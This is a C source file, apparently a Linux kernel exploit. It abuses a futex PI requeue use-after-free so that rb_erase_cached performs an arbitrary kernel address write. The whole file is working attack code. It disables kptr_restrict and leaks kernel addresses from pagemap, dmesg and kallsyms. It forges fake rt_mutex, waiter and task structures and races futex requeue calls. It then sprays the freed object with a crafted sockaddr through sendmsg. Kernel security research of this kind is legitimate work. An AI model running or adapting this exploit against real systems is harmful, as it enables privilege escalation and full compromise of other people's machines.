/* uaf23_test.c — 构造 rb_erase_cached 命中 parent->rb_right = child，实现任意地址写值 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <stdlib.h>
#include <pthread.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/uio.h>
#include <linux/futex.h>
#include <time.h>

static volatile uint32_t *f_target,*f_wait,*f_chain,*f_hold;
static volatile int waiter_ready, owner_started, waiter_waiting, forge_now, fired;
static int sv[2];
static void *fake_lock,*fake_task;
static uint64_t alias_lock,alias_task,linear_base;
#define W_OFF 0x100
#define VAL_OFF 0x200

static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}
static uint64_t pagemap_pfn(void *p){
  int fd=open("/proc/self/pagemap",O_RDONLY); if(fd<0) return 0;
  uint64_t e=0; off_t off=((uintptr_t)p/4096)*8;
  if(pread(fd,&e,8,off)!=8){ close(fd); return 0; }
  close(fd); if(!(e&(1ULL<<63))) return 0; return e&((1ULL<<55)-1);
}
static uint64_t sh(const char *c){
  FILE *f=popen(c,"r"); if(!f) return 0;
  char l[256]; uint64_t v=0;
  if(fgets(l,sizeof l,f)){ char *p=strstr(l,"0x"); if(!p) p=strstr(l,"ffffff"); if(p) v=strtoull(p,NULL,16); }
  pclose(f); return v;
}
static void *waiter_thread(void *x){
  (void)x;
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec+=1;
  waiter_waiting=1;
  long w=fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
  printf("W: wait ret=%ld errno=%d\n",w,errno);
  long lh=fop(f_hold,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("W: holds f_hold ret=%ld\n",lh);
  while(!forge_now){ for(volatile int i=0;i<20000;i++); }
  struct sockaddr_un sa; memset(&sa,0,sizeof sa); sa.sun_family=AF_UNIX;
  unsigned char *raw=(unsigned char*)&sa;
  *(uint64_t*)(raw+0x08)=0UL;
  *(uint64_t*)(raw+0x10)=alias_lock;
  *(uint32_t*)(raw+0x18)=120;          /* W->prio @ W+0x40 → requeue=false 跳过第一跳 dequeue */
  struct iovec iov; char b[8]="x"; iov.iov_base=b; iov.iov_len=1;
  struct msghdr m; memset(&m,0,sizeof m);
  m.msg_name=&sa; m.msg_namelen=sizeof sa; m.msg_iov=&iov; m.msg_iovlen=1;
  sendmsg(sv[0],&m,MSG_DONTWAIT);
  fired=1;
  for(;;){ for(volatile int i=0;i<20000;i++); if(fired>1) break; }
  return NULL;
}
static void *owner_thread(void *x){
  (void)x;
  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  long lch=fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("O: chain ret=%ld\n",lch);
  return NULL;
}
static void *contender(void *x){
  (void)x;
  printf("C: trigger...\n"); fflush(stdout);
  long l=fop(f_hold,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("C: ret=%ld errno=%d\n",l,errno);
  return NULL;
}

int main(void){
  if(socketpair(AF_UNIX,SOCK_DGRAM,0,sv)) return 1;
  system("echo 0 > /proc/sys/kernel/kptr_restrict 2>/dev/null");
  fake_lock=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0);
  fake_task=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0);
  memset(fake_lock,0,4096); memset(fake_task,0,4096);
  linear_base=sh("dmesg | grep -a '    memory  :' | head -1");
  uint64_t slide=sh("grep -E ' D init_task$' /proc/kallsyms | head -1");
  if(slide) slide -= 0xffffff800a36b000ULL;
  alias_lock=linear_base + ((pagemap_pfn(fake_lock)<<12) - 0x40000000ULL);
  alias_task=linear_base + ((pagemap_pfn(fake_task)<<12) - 0x40000000ULL);
  if(!linear_base||!alias_lock||!alias_task){ printf("setup fail\n"); return 1; }
  uint64_t TARGET = alias_task + 0x40;      /* 写入目标 */
  uint64_t VALUE  = alias_lock + VAL_OFF;   /* 写入值 */
  *(volatile uint32_t*)((char*)fake_task+0x40)=0x41414141;
  *(volatile uint64_t*)((char*)fake_task+0x48)=0;          /* parent->rb_left != node */
  *(volatile uint32_t*)((char*)fake_task+0x84)=120;
  *(volatile uint64_t*)((char*)fake_task+0x864)=0;
  *(volatile uint64_t*)((char*)fake_task+0x888)=alias_lock+W_OFF;
  /* fake lock */
  *(volatile uint64_t*)((char*)fake_lock+0x08)=alias_lock+W_OFF;
  *(volatile uint64_t*)((char*)fake_lock+0x10)=alias_lock+W_OFF;
  *(volatile uint64_t*)((char*)fake_lock+0x18)=alias_task|1ULL;
  /* fake waiter */
  *(volatile uint64_t*)((char*)fake_lock+W_OFF+0x00)=(TARGET-8)|3ULL;  /* parent_color */
  *(volatile uint64_t*)((char*)fake_lock+W_OFF+0x08)=0;                /* rb_right=NULL */
  *(volatile uint64_t*)((char*)fake_lock+W_OFF+0x10)=VALUE;            /* rb_left = 值 */
  *(volatile uint64_t*)((char*)fake_lock+W_OFF+0x30)=0;
  *(volatile uint64_t*)((char*)fake_lock+W_OFF+0x38)=alias_lock;       /* lock */
  *(volatile uint32_t*)((char*)fake_lock+W_OFF+0x40)=100;  /* fake_waiter->prio != task prio */
  printf("linear=0x%lx lock=0x%lx task=0x%lx TARGET=0x%lx VALUE=0x%lx\n",
    (unsigned long)linear_base,(unsigned long)alias_lock,(unsigned long)alias_task,
    (unsigned long)TARGET,(unsigned long)VALUE);
  printf("before: 0x%08x\n",(unsigned)*(volatile uint32_t*)((char*)fake_task+0x40));
  fflush(stdout);
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_hold  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;*f_hold=0;
  pthread_t tw,to,tc;
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  usleep(100000);
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno); fflush(stdout);
  sleep(2);
  forge_now=1;
  for(volatile int i=0;i<500000;i++);
  { int w=0; while(!fired && w<2000){ for(volatile int i=0;i<10000;i++); w++; } }
  printf("fired=%d\n",fired); fflush(stdout);
  pthread_create(&tc,NULL,contender,NULL);
  sleep(2);
  printf("AFTER : 0x%016lx (expect 0x%lx)\n",
    (unsigned long)*(volatile uint64_t*)((char*)fake_task+0x40),(unsigned long)VALUE);
  fflush(stdout);
  printf("done\n");
  return 0;
}
